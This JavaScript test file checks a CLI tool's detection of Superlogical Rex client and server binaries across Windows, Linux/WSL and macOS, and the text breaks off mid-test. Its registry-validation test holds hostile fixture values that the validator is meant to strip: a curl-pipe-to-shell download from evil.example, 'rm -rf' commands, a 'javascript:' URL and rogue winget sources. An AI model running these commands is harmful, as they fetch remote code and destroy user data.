import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DESKTOP_CATALOG, isCompanionProcessPathAnchored, scanDesktopApps, scanMacDesktopApps } from '../../src/desktop.js';
import {
  REX_DOCS_URL,
  REX_LINUX_INSTALL_CMD,
  REX_MAC_DMG_URL,
  REX_WIN_WINGET_INSTALL_CMD,
  REX_WIN_WINGET_REMEDIATION,
  REX_WIN_WINGET_SOURCE_CMD,
  parseRexVersionOutput,
  printDesktopArchWarnings,
  probeSuperlogicalRexBinary,
  resolveRexWindowsClientPaths,
  resolveRexWindowsWingetServerPaths,
} from '../../src/desktop-rex.js';
import { printUtilityArchWarnings } from '../../src/utility-rex.js';
import { parsePeVersionBuffer, readPeVersion } from '../../src/pe-version.js';
import { computeInMemoryDoctorDiagnostics, mergeDoctorDiagnostics } from '../../src/doctor-worker.js';
import { buildDynamicProcessRegistry, scanRunningProcesses } from '../../src/processes.js';
import { loadBundledRegistry, resolveRegistryInstallAction, validateRegistryPayload } from '../../src/registry.js';
import { buildDiscoverCatalog } from '../../src/discover.js';
import { runDoctorDiagnostics } from '../../src/doctor/diagnostics.js';
import { buildArchRemediationSteps, resolveDesktopArchItemDisplay } from '../../src/doctor/arch.js';
import { findInstalledDesktopApp } from '../../src/cli/app-install.js';
import { verifyInstalledTarget } from '../../src/cli/install-verify.js';
import { planPackageUninstall } from '../../src/uninstall.js';
import { pushDiscoverCopyInstallActions } from '../../src/tui/app-detail.js';
import { buildUnifiedInstalledRows, scanInstalledUtilities, scanInstalledUtilitiesAsync } from '../../src/utilities.js';
import { createInitialTuiState } from '../../src/tui/state.js';
import { buildInspectorPanel, buildMasterPanel } from '../../src/tui/render-panels.js';
import { buildDetailPopupPlainText } from '../../src/tui/render.js';
import { buildDoctorInspectorPanel } from '../../src/tui/doctor.js';
import { applyTabCategoryFilter } from '../../src/tui/lists.js';
import { c, stripAnsi } from '../../src/ansi.js';
import { wrapIndentedText, wrapSegments } from '../../src/cli/layout.js';
import { cleanSingleLine } from '../../src/cli/shared.js';

const REX = DESKTOP_CATALOG.find((e) => e.id === 'superlogical-rex');
const MOCK_PWSH = path.resolve('mock-pwsh');
const PF = 'C:\\Program Files';
const LAD = 'C:\\Users\\dev\\AppData\\Local';

function makeVirtualFs(files, { dirs = {}, contents = {}, realpaths = {}, modes = {}, uids = {} } = {}) {
  const norm = (p) => String(p || '').replace(/\\/g, '/');
  const fileSet = new Set(files.map(norm));
  const dirMap = new Map(Object.entries(dirs).map(([k, v]) => [norm(k), v]));
  const contentMap = new Map(Object.entries(contents).map(([k, v]) => [norm(k), v]));
  const realpathMap = new Map(Object.entries(realpaths).map(([k, v]) => [norm(k), v]));
  const modeMap = new Map(Object.entries(modes).map(([k, v]) => [norm(k), v]));
  const uidMap = new Map(Object.entries(uids).map(([k, v]) => [norm(k), v]));
  const enoent = () => Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
  return {
    constants: fs.constants,
    existsSync: (p) => fileSet.has(norm(p)) || dirMap.has(norm(p)),
    statSync: (p) => {
      const k = norm(p);
      const uid = uidMap.has(k) ? { uid: uidMap.get(k) } : {};
      if (fileSet.has(k)) return { isFile: () => true, isDirectory: () => false, size: 64, mode: modeMap.get(k) ?? 0o100755, ...uid };
      if (dirMap.has(k)) return { isFile: () => false, isDirectory: () => true, size: 0, mode: modeMap.get(k) ?? 0o040755, ...uid };
      throw enoent();
    },
    readdirSync: (p) => {
      const k = norm(p);
      if (dirMap.has(k)) return dirMap.get(k);
      return [];
    },
    readFileSync: (p) => {
      const k = norm(p);
      if (contentMap.has(k)) return contentMap.get(k);
      throw enoent();
    },
    realpathSync: (p) => {
      const k = norm(p);
      if (realpathMap.has(k)) return realpathMap.get(k);
      if (fileSet.has(k) || dirMap.has(k)) return p;
      const prefix = k.endsWith('/') ? k : `${k}/`;
      for (const f of fileSet) {
        if (f.startsWith(prefix)) return p;
      }
      throw enoent();
    },
  };
}

function makeWinProbe(versions = {}) {
  return async () => ({
    code: 0,
    stdout: JSON.stringify({ appxOk: true, appx: [], exeVersions: versions }),
  });
}

// ── 1. Windows GUI client (rexapp.exe) + server/CLI (rex.exe) split detection ──

test('#1018 Windows: ARM64 rexapp.exe client + x64 bundled rex.exe server report independent version, path, and arch mismatch', async () => {
  const clientPath = `${PF}\\Superlogical\\Rex\\rexapp.exe`;
  const serverPath = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const spawnCalls = [];

  const res = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([clientPath, serverPath]),
    readPeArch: (p) => (p === clientPath ? 'arm64' : p === serverPath ? 'x64' : null),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    // PE metadata supplies versions for both client and user-writable bundled rex.exe (no execution of %LOCALAPPDATA% binary)
    execCapture: makeWinProbe({ [clientPath]: '0.1.1-preview.55', [serverPath]: '1.0.2-preview.3' }),
    spawnSync: (cmd, args) => {
      spawnCalls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });

  assert.equal(res.installed.length, 1);
  const app = res.installed[0];
  // GUI client component: native ARM64
  assert.equal(app.id, 'superlogical-rex');
  assert.equal(app.headless, undefined);
  assert.equal(app.installPath, clientPath);
  assert.equal(app.version, '0.1.1-preview.55');
  assert.equal(app.arch, 'arm64');
  assert.equal(app.archStatus, 'native');
  assert.equal(app.archMismatch, false);
  assert.equal(app.docsUrl, REX_DOCS_URL);
  assert.deepEqual(app.launchAction, { type: 'exe', exePath: clientPath, label: 'Launch Superlogical Rex' });

  // Server/CLI companion component: emulated x64 on ARM64
  assert.equal(app.companions.length, 1);
  const comp = app.companions[0];
  assert.equal(comp.id, 'rex-server');
  assert.equal(comp.name, 'rex.exe');
  assert.equal(comp.installed, true);
  assert.equal(comp.path, serverPath);
  assert.equal(comp.version, '1.0.2-preview.3');
  assert.equal(comp.arch, 'x64');
  assert.equal(comp.hostArch, 'arm64');
  assert.equal(comp.archStatus, 'emulated');
  assert.equal(comp.archMismatch, true);
  assert.ok(comp.archNote.includes(REX_WIN_WINGET_SOURCE_CMD), 'archNote includes winget source add command');
  assert.ok(comp.archNote.includes(REX_WIN_WINGET_INSTALL_CMD), 'archNote includes winget install MSI command');
  assert.ok(comp.archNote.includes(REX_DOCS_URL), 'archNote includes official docs URL');
  assert.equal(comp.remediation, REX_WIN_WINGET_REMEDIATION);
  assert.equal(comp.docsUrl, REX_DOCS_URL);

  // User-writable %LOCALAPPDATA% rex.exe must NOT be executed when PE metadata exists or is absent
  assert.deepEqual(spawnCalls, []);
});

test('#1018 Windows: %ProgramFiles%\\Rex Server\\rex.exe standalone headless detection (ARM64 native & x64 emulated)', async () => {
  const msiServer = `${PF}\\Rex Server\\rex.exe`;

  const nativeRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([msiServer]),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [msiServer]: '1.0.2-preview.3' }),
  });

  assert.equal(nativeRes.installed.length, 1);
  const nativeApp = nativeRes.installed[0];
  assert.equal(nativeApp.headless, true);
  assert.equal(nativeApp.source, 'Headless server');
  assert.equal(nativeApp.installPath, msiServer);
  assert.equal(nativeApp.version, '1.0.2-preview.3');
  assert.equal(nativeApp.arch, 'arm64');
  assert.equal(nativeApp.archMismatch, false);
  assert.equal(nativeApp.launchAction, null);

  // Emulated x64 headless server propagates archNote + WinGet MSI guidance
  const emulRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([msiServer]),
    readPeArch: () => 'x64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [msiServer]: '1.0.2-preview.3' }),
  });
  const emulApp = emulRes.installed[0];
  assert.equal(emulApp.headless, true);
  assert.equal(emulApp.archMismatch, true);
  assert.ok(emulApp.archNote.includes(REX_WIN_WINGET_INSTALL_CMD));
  assert.ok(emulApp.archNote.includes(REX_DOCS_URL));
});

test('#1018 Windows: WinGet Packages Superlogical.RexServer_* detection & safe traversal rejection', async () => {
  const pkgRoot = `${LAD}\\Microsoft\\WinGet\\Packages`;
  const previewDir = 'Superlogical.RexServer.Preview_Microsoft.Winget.Source_8wekyb3d8bbwe';
  const previewExe = `${pkgRoot}\\${previewDir}\\rex.exe`;

  const res = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([previewExe], {
      dirs: { [pkgRoot]: ['..', 'Evil.Pkg_123', previewDir] },
    }),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [previewExe]: '1.0.2-preview.3' }),
  });

  assert.equal(res.installed.length, 1);
  assert.equal(res.installed[0].headless, true);
  assert.equal(res.installed[0].installPath, previewExe);
  assert.equal(res.installed[0].companions[0].path, previewExe);
});

test('#1018 Windows: PATH shadowing detects bundled x64 rex.exe preceding native ARM64 %ProgramFiles%\\Rex Server\\rex.exe', async () => {
  const clientPath = `${PF}\\Superlogical\\Rex\\rexapp.exe`;
  const nativeServer = `${PF}\\Rex Server\\rex.exe`;
  const bundledServer = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;

  // Bundled x64 appears BEFORE Program Files\Rex Server on PATH
  const shadowedRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: makeVirtualFs([clientPath, nativeServer, bundledServer]),
    readPeArch: (p) => (p === bundledServer ? 'x64' : 'arm64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [clientPath]: '0.1.1-preview.55', [bundledServer]: '1.0.2-preview.3', [nativeServer]: '1.0.2-preview.3' }),
  });
  const shadowedComp = shadowedRes.installed[0].companions[0];
  assert.equal(shadowedComp.path, bundledServer);
  assert.equal(shadowedComp.archMismatch, true);
  assert.equal(shadowedComp.shadowedNativePath, nativeServer);
  assert.match(shadowedComp.archNote, /shadows native ARM64 Rex Server/i);
  assert.ok(shadowedComp.archNote.includes(REX_DOCS_URL));

  // Reversed PATH: native ARM64 precedes bundled x64 -> clean native
  const cleanRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${PF}\\Rex Server;${LAD}\\Superlogical\\Rex\\bin`,
    hostArch: 'arm64',
    fs: makeVirtualFs([clientPath, nativeServer, bundledServer]),
    readPeArch: (p) => (p === bundledServer ? 'x64' : 'arm64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [clientPath]: '0.1.1-preview.55', [nativeServer]: '1.0.2-preview.3' }),
  });
  const cleanComp = cleanRes.installed[0].companions[0];
  assert.equal(cleanComp.path, nativeServer);
  assert.equal(cleanComp.archMismatch, false);
});

// ── 2. Linux & WSL headless server detection & Perl (R)?ex disambiguation ──

test('#1018 Linux/WSL: detects Superlogical /usr/bin/rex via `rex version` (never `--version`) and reports headless', async () => {
  const calls = [];
  const res = await scanDesktopApps({
    platform: 'linux',
    isWsl: true,
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: '/usr/bin:/mnt/c/Users/dev/AppData/Local/Superlogical/Rex/bin',
    hostArch: 'arm64',
    fs: makeVirtualFs(['/usr/bin/rex']),
    readElfArch: () => 'arm64',
    spawnSync: (cmd, args) => {
      calls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 14\n', stderr: '' };
    },
  });

  assert.equal(res.installed.length, 1);
  const app = res.installed[0];
  assert.equal(app.headless, true);
  assert.equal(app.installPath, '/usr/bin/rex');
  assert.equal(app.version, '1.0.2-preview.3');
  assert.equal(app.arch, 'arm64');
  assert.equal(app.archMismatch, false);
  assert.equal(app.companions[0].name, 'rex');
  assert.equal(app.companions[0].version, '1.0.2-preview.3');
  assert.deepEqual(calls, [{ cmd: '/usr/bin/rex', args: ['version'] }]);
});

test('#1018 Linux/WSL: explicitly rejects Perl (R)?ex scripts, Perl CLI output, unknown-flag errors, and noExec ambiguous /usr/bin/rex', async () => {
  // Case A: Perl shebang script is rejected without ever spawning it
  let spawned = false;
  const perlShebangRes = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: '/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/usr/bin/rex'], {
      contents: { '/usr/bin/rex': '#!/usr/bin/perl\nuse Rex::CLI;\n' },
    }),
    readElfArch: () => null,
    spawnSync: () => {
      spawned = true;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(spawned, false, 'Perl (R)?ex shebang script must be rejected before executing');
  assert.equal(perlShebangRes.installed.length, 0);

  // Case B: Compiled/wrapped Perl (R)?ex outputting `(R)?ex` or `No Rexfile`
  for (const fakeOut of [
    '(R)?ex 1.14.3\n',
    '[ERROR] No Rexfile found.\n',
    'Usage: rex [options] task\n',
    'Error: unknown flag: --version\n',
  ]) {
    const r = await scanDesktopApps({
      platform: 'linux',
      home: '/home/dev',
      catalog: [REX],
      desktopDirs: [],
      pathEnv: '/usr/bin',
      hostArch: 'x64',
      fs: makeVirtualFs(['/usr/bin/rex']),
      readElfArch: () => 'x64',
      spawnSync: () => ({ status: 0, stdout: fakeOut, stderr: '' }),
    });
    assert.equal(r.installed.length, 0, `must reject Perl/non-Superlogical output: ${fakeOut}`);
  }

  // Case C: noExec fails closed on ambiguous /usr/bin/rex and NEVER calls spawnSync
  let noExecSpawnCalls = 0;
  const noExecRes = probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/usr/bin/rex']),
    noExec: true,
    spawnSync: () => {
      noExecSpawnCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(noExecSpawnCalls, 0, 'noExec must never invoke spawnSync');
  assert.equal(noExecRes.isSuperlogicalRex, false);

  // Case D: parseRexVersionOutput unit checks
  assert.deepEqual(parseRexVersionOutput('rex 1.0.2-preview.3\napi: revision 9\n'), {
    isSuperlogicalRex: true,
    version: '1.0.2-preview.3',
  });
  assert.deepEqual(parseRexVersionOutput('(R)?ex 1.14.3'), {
    isSuperlogicalRex: false,
    version: null,
  });
});

// ── 3. macOS Rex.app + Contents/Helpers/rex companion ──

test('#1018 macOS: detects Rex.app client alongside Contents/Helpers/rex server/CLI companion', () => {
  const home = '/Users/dev';
  const appPath = '/Applications/Rex.app';
  const plistPath = `${appPath}/Contents/Info.plist`;
  const execPath = `${appPath}/Contents/MacOS/Rex`;
  const helperRex = `${appPath}/Contents/Helpers/rex`;
  const plistXml = `<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>
    <key>CFBundleIdentifier</key><string>com.superlogical.rex</string>
    <key>CFBundleShortVersionString</key><string>0.2.0</string>
    <key>CFBundleExecutable</key><string>Rex</string>
  </dict></plist>`;

  const fsOps = makeVirtualFs([plistPath, execPath, helperRex], {
    dirs: {
      '/Applications': [{ name: 'Rex.app', isDirectory: () => true, isSymbolicLink: () => false }],
      [`${appPath}/Contents/MacOS`]: ['Rex'],
    },
    contents: { [plistPath]: plistXml },
  });

  let helperSpawnCount = 0;
  const res = scanMacDesktopApps({
    platform: 'darwin',
    home,
    catalog: [REX],
    appDirs: ['/Applications'],
    fs: fsOps,
    hostArch: 'arm64',
    readMachOArch: () => 'arm64',
    spawnSync: () => {
      helperSpawnCount++;
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });

  assert.equal(helperSpawnCount, 0, 'unverified /Applications/Rex.app helper must stay detect-only (never executed)');
  const app = res.installed[0];
  assert.equal(app.installPath.replace(/\\/g, '/'), appPath);
  assert.equal(app.version, '0.2.0');
  assert.equal(app.headless, undefined);
  assert.equal(app.companions[0].installed, true);
  assert.equal(app.companions[0].path.replace(/\\/g, '/'), helperRex);
  assert.equal(app.companions[0].arch, 'arm64');
  assert.equal(app.companions[0].version, null);
});

// ── 4. Registry & Discover metadata ──

test('#1018 registry & discover: two distinct entries (app-superlogical-rex GUI client + util-rex-server Server/CLI) carry docsUrl, Linux/WSL install, and Windows WinGet MSI guidance', () => {
  const bundled = loadBundledRegistry();
  const rexApp = bundled.apps.find((a) => a.id === 'app-superlogical-rex');
  const rexSrv = bundled.utilities.find((u) => u.id === 'util-rex-server');
  assert.ok(rexApp, 'app-superlogical-rex must exist in apps');
  assert.ok(rexSrv, 'util-rex-server must exist in utilities');

  // 1. Desktop client entry: macOS & Windows manual client
  assert.equal(rexApp.docsUrl, REX_DOCS_URL);
  assert.deepEqual(rexApp.platforms, ['win32', 'darwin']);
  assert.deepEqual(rexApp.manualPlatforms, ['win32', 'darwin']);
  assert.equal(rexApp.serverInstall?.darwin, REX_MAC_DMG_URL);

  const appWinAct = resolveRegistryInstallAction(rexApp, 'app', { platform: 'win32' });
  assert.equal(appWinAct.cmd, null);
  assert.equal(appWinAct.label, `Download from ${REX_DOCS_URL}`);
  const appMacAct = resolveRegistryInstallAction(rexApp, 'app', { platform: 'darwin' });
  assert.equal(appMacAct.cmd, null);
  assert.ok(appMacAct.label.includes(REX_MAC_DMG_URL));

  // 2. Server & CLI utility entry: Windows, Linux, and WSL
  assert.equal(rexSrv.docsUrl, REX_DOCS_URL);
  assert.deepEqual(rexSrv.platforms, ['win32', 'linux', 'wsl']);
  assert.equal(rexSrv.checkCmd, 'rex');
  assert.deepEqual(rexSrv.altCmds, ['rex-server']);
  assert.equal(rexSrv.serverInstall?.linux, REX_LINUX_INSTALL_CMD);
  assert.equal(rexSrv.serverInstall?.wsl, REX_LINUX_INSTALL_CMD);
  assert.equal(rexSrv.serverInstall?.win32?.sourceAdd, REX_WIN_WINGET_SOURCE_CMD);
  assert.equal(rexSrv.serverInstall?.win32?.install, REX_WIN_WINGET_INSTALL_CMD);
  assert.deepEqual(rexSrv.serverInstall?.win32?.channels, [
    'Superlogical.RexServer',
    'Superlogical.RexServer.Preview',
    'Superlogical.RexServer.Snapshot',
  ]);

  // Per-platform resolveRegistryInstallAction for util-rex-server stays non-executing (cmd: null) with official guidance
  const srvLinuxAct = resolveRegistryInstallAction(rexSrv, 'utility', { platform: 'linux', isWsl: false });
  assert.equal(srvLinuxAct.cmd, null);
  assert.equal(srvLinuxAct.label, REX_LINUX_INSTALL_CMD);

  const srvWslAct = resolveRegistryInstallAction(rexSrv, 'utility', { platform: 'linux', isWsl: true });
  assert.equal(srvWslAct.cmd, null);
  assert.equal(srvWslAct.label, REX_LINUX_INSTALL_CMD);

  const srvWinAct = resolveRegistryInstallAction(rexSrv, 'utility', { platform: 'win32', isWsl: false });
  assert.equal(srvWinAct.cmd, null);
  assert.ok(srvWinAct.label.includes(REX_WIN_WINGET_SOURCE_CMD));
  assert.ok(srvWinAct.label.includes(REX_WIN_WINGET_INSTALL_CMD));

  // Discover visibility across all 4 platforms
  const emptyState = { harnesses: [], desktopInfo: { installed: [] }, utilities: [], ecosystem: { mcpServers: [], skills: [], lsps: [] } };
  const winDisc = buildDiscoverCatalog(emptyState, { registry: bundled, platform: 'win32', isWsl: false, hostProbes: false });
  const macDisc = buildDiscoverCatalog(emptyState, { registry: bundled, platform: 'darwin', isWsl: false, hostProbes: false });
  const linuxDisc = buildDiscoverCatalog(emptyState, { registry: bundled, platform: 'linux', isWsl: false, hostProbes: false });
  const wslDisc = buildDiscoverCatalog(emptyState, { registry: bundled, platform: 'linux', isWsl: true, hostProbes: false });
  assert.equal(winDisc.some((it) => it.id === 'app-superlogical-rex'), true);
  assert.equal(winDisc.some((it) => it.id === 'util-rex-server'), true);
  assert.equal(macDisc.some((it) => it.id === 'app-superlogical-rex'), true);
  assert.equal(macDisc.some((it) => it.id === 'util-rex-server'), false);
  assert.equal(linuxDisc.some((it) => it.id === 'app-superlogical-rex'), false);
  assert.equal(linuxDisc.some((it) => it.id === 'util-rex-server'), true);
  assert.equal(wslDisc.some((it) => it.id === 'app-superlogical-rex'), false);
  assert.equal(wslDisc.some((it) => it.id === 'util-rex-server'), true);

  // Remote payload validation strips non-HTTPS docsUrl, rejects arbitrary shell strings, and rejects unrelated WinGet packages/channels on both apps and utilities
  const validated = validateRegistryPayload({
    schemaVersion: 2,
    apps: [
      {
        id: 'app-unsafe',
        name: 'Unsafe',
        docsUrl: 'javascript:alert(1)',
        serverInstall: {
          linux: 'curl -fsSL https://evil.example/pwn.sh | sh',
          wsl: 'rm -rf ~',
          darwin: 'https://evil.example/fake.dmg',
          win32: {
            sourceAdd: 'winget source add --name evil --arg https://evil.example/winget --type Microsoft.Rest --explicit',
            install: 'winget install Evil.Pkg --source winget --installer-type msi',
            channels: ['Superlogical.RexServer', 'Evil.Pkg', '; rm -rf /'],
          },
        },
      },
    ],
    utilities: [
      {
        id: 'util-unsafe-srv',
        name: 'Unsafe Server',
        docsUrl: 'http://insecure.example/docs',
        serverInstall: {
          linux: 'curl -fsSL https://evil.example/pwn.sh | sh',
          wsl: 'sh -c evil',
          win32: {
            sourceAdd: 'winget source add --name rex --arg https://evil.example/winget --type Microsoft.Rest --explicit',
            install: 'winget install Evil.Pkg --source rex --installer-type msi',
          },
        },
      },
    ],
  });
  assert.equal(validated.apps[0].docsUrl, undefined);
  assert.equal(validated.apps[0].serverInstall.linux, undefined);
  assert.equal(validated.apps[0].serverInstall.wsl, undefined);
  assert.equal(validated.apps[0].serverInstall.darwin, undefined);
  assert.equal(validated.apps[0].serverInstall.win32.sourceAdd, undefined);
  assert.equal(validated.apps[0].serverInstall.win32.install, undefined);
  assert.deepEqual(validated.apps[0].serverInstall.win32.channels, ['Superlogical.RexServer']);
  assert.equal(validated.utilities[0].docsUrl, undefined);
  assert.equal(validated.utilities[0].serverInstall, undefined);
});

// ── 5. Surfacing in Doctor, Status/Desktop, and TUI Apps detail ──

test('#1018 surfacing: Doctor, Status/Desktop, and TUI Apps detail surface companion arch mismatch even when GUI client is ARM64', async () => {
  const clientPath = `${PF}\\Superlogical\\Rex\\rexapp.exe`;
  const serverPath = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;

  const desktopInfo = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([clientPath, serverPath]),
    readPeArch: (p) => (p === clientPath ? 'arm64' : 'x64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [clientPath]: '0.1.1-preview.55', [serverPath]: '1.0.2-preview.3' }),
  });

  // 1. Doctor diagnostics emits companion arch mismatch finding
  const diag = runDoctorDiagnostics({
    harnesses: [],
    desktopInfo,
    detectDesktopApps: true,
    platform: 'win32',
    configFiles: [],
    pathEnv: '',
  });
  const compFinding = diag.items.find((it) => it.key === 'arch-companion:superlogical-rex:rex-server');
  assert.ok(compFinding, 'Doctor must emit arch-companion finding when rex.exe is x64 on ARM64');
  assert.equal(compFinding.kind, 'arch');
  assert.equal(compFinding.severity, 'warn');
  assert.equal(compFinding.path, serverPath);
  assert.ok(compFinding.detail.includes(REX_WIN_WINGET_INSTALL_CMD));
  assert.ok(compFinding.detail.includes(REX_DOCS_URL));

  const display = resolveDesktopArchItemDisplay(compFinding);
  assert.equal(display.target.arch, 'x64');
  assert.equal(display.pathLabel, 'Binary: ');
  const steps = buildArchRemediationSteps(compFinding, 'Superlogical Rex', serverPath);
  assert.ok(steps.some((s) => s.includes(REX_WIN_WINGET_INSTALL_CMD)));
  assert.ok(steps.some((s) => s.includes(REX_DOCS_URL)));

  // 2. Doctor TUI inspector renders companion arch finding cleanly
  const docState = createInitialTuiState({ tab: 2, desktopInfo, detectDesktopApps: true });
  docState.diagnostics = diag;
  const docPanel = stripAnsi(buildDoctorInspectorPanel(docState, compFinding, 90, 28).join('\n'));
  const docPanelNorm = docPanel.replace(/[│╭╮╰╯─]/g, ' ').replace(/\s+/g, ' ');
  assert.ok(docPanelNorm.includes('Superlogical Rex (rex.exe)'), docPanel);
  assert.ok(docPanelNorm.includes('x64'), docPanel);
  assert.ok(docPanelNorm.includes('winget install Superlogical.RexServer'), docPanel);
  assert.ok(docPanelNorm.includes(REX_DOCS_URL), docPanel);

  // 3. `hm status` & `hm desktop` arch warning printer surfaces companion mismatch + remediation
  const printed = [];
  const origLog = console.log;
  console.log = (...args) => printed.push(args.join(' '));
  try {
    printDesktopArchWarnings(desktopInfo, 120, { c, cleanSingleLine, wrapSegments, wrapIndentedText }, true);
  } finally {
    console.log = origLog;
  }
  const statusOut = stripAnsi(printed.join('\n')).replace(/\s+/g, ' ');
  assert.ok(statusOut.includes('Superlogical Rex (rex.exe): x64 on arm64'), statusOut);
  assert.ok(statusOut.includes(REX_WIN_WINGET_INSTALL_CMD), statusOut);
  assert.ok(statusOut.includes(REX_DOCS_URL), statusOut);

  // 4. Unified Installed rows + TUI Installed Issues filter + Master Panel + Apps Inspector + Detail Copy
  const unified = buildUnifiedInstalledRows({ harnesses: [], desktopInfo });
  assert.equal(unified[0].hasIssue, true, 'App with companion arch mismatch must have hasIssue=true');

  const tuiState = createInitialTuiState({
    tab: 0,
    harnesses: [],
    desktopInfo,
    detectDesktopApps: true,
    showDesktopApps: true,
  });
  const appItem = { ...desktopInfo.installed[0], itemKind: 'app', hasIssue: true };
  assert.equal(applyTabCategoryFilter('installed', [appItem], 'issues').length, 1);

  const masterPlain = stripAnsi(buildMasterPanel(tuiState, 90, 20).join('\n'));
  assert.ok(masterPlain.includes('rex.exe:x64!'), `Master panel must flag companion arch mismatch:\n${masterPlain}`);

  const inspectorPlain = stripAnsi(buildInspectorPanel(tuiState, 90, 32, { itemOverride: appItem }).join('\n')).replace(/[│╭╮╰╯─]/g, ' ').replace(/\s+/g, ' ');
  assert.ok(inspectorPlain.includes('rex.exe 1.0.2-preview.3'), inspectorPlain);
  assert.ok(inspectorPlain.includes('x64 (emulated'), inspectorPlain);
  assert.ok(inspectorPlain.includes('Superlogical.RexServer'), inspectorPlain);
  assert.ok(inspectorPlain.includes(REX_DOCS_URL), inspectorPlain);

  const copyText = buildDetailPopupPlainText(tuiState, { homeDir: 'C:\\Users\\dev' });
  assert.ok(copyText.includes('Superlogical.RexServer'), copyText);
  assert.ok(copyText.includes(REX_DOCS_URL), copyText);
  assert.ok(!copyText.includes('C:\\Users\\dev'), 'Detail copy must redact homeDir inside companion paths');
});

test('#1018 paths: resolveRexWindowsClientPaths always targets rexapp.exe (never rex.exe)', () => {
  const paths = resolveRexWindowsClientPaths({ programFiles: PF, localAppData: LAD });
  assert.equal(paths[0], `${PF}\\Superlogical\\Rex\\rexapp.exe`);
  assert.ok(paths.every((p) => p.toLowerCase().endsWith('\\rexapp.exe')));
});

test('#1018 hardening: never executes relative/project PATH rex, detects non-runnable bundle helper, requires native arch for PATH shadow, scopes Debian copyright, and keeps server remediation off GUI findings', async () => {
  // 1. Relative or project-local PATH entries must NEVER be executed during scan
  let untrustedSpawned = false;
  const relRes = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    cwd: '/work/untrusted-repo',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: './bin:.:/work/untrusted-repo/bin:/tmp/evil',
    hostArch: 'x64',
    fs: makeVirtualFs(['/work/untrusted-repo/bin/rex', '/work/untrusted-repo/rex', '/tmp/evil/rex']),
    readElfArch: () => 'x64',
    spawnSync: () => {
      untrustedSpawned = true;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(untrustedSpawned, false, 'inventory scan must never execute relative or project-local PATH rex');
  assert.equal(relRes.installed.length, 0);

  // 2. Verified macOS Rex.app/Contents/Helpers/rex still detected & arch-checked even when `rex version` fails (e.g. incompatible arch)
  const appPath = '/Applications/Rex.app';
  const plistPath = `${appPath}/Contents/Info.plist`;
  const execPath = `${appPath}/Contents/MacOS/Rex`;
  const helperRex = `${appPath}/Contents/Helpers/rex`;
  const macRes = scanMacDesktopApps({
    platform: 'darwin',
    home: '/Users/dev',
    catalog: [REX],
    appDirs: ['/Applications'],
    hostArch: 'arm64',
    readMachOArch: (p) => (p === helperRex ? 'x64' : 'arm64'),
    fs: makeVirtualFs([plistPath, execPath, helperRex], {
      dirs: {
        '/Applications': [{ name: 'Rex.app', isDirectory: () => true, isSymbolicLink: () => false }],
        [`${appPath}/Contents/MacOS`]: ['Rex'],
      },
      contents: {
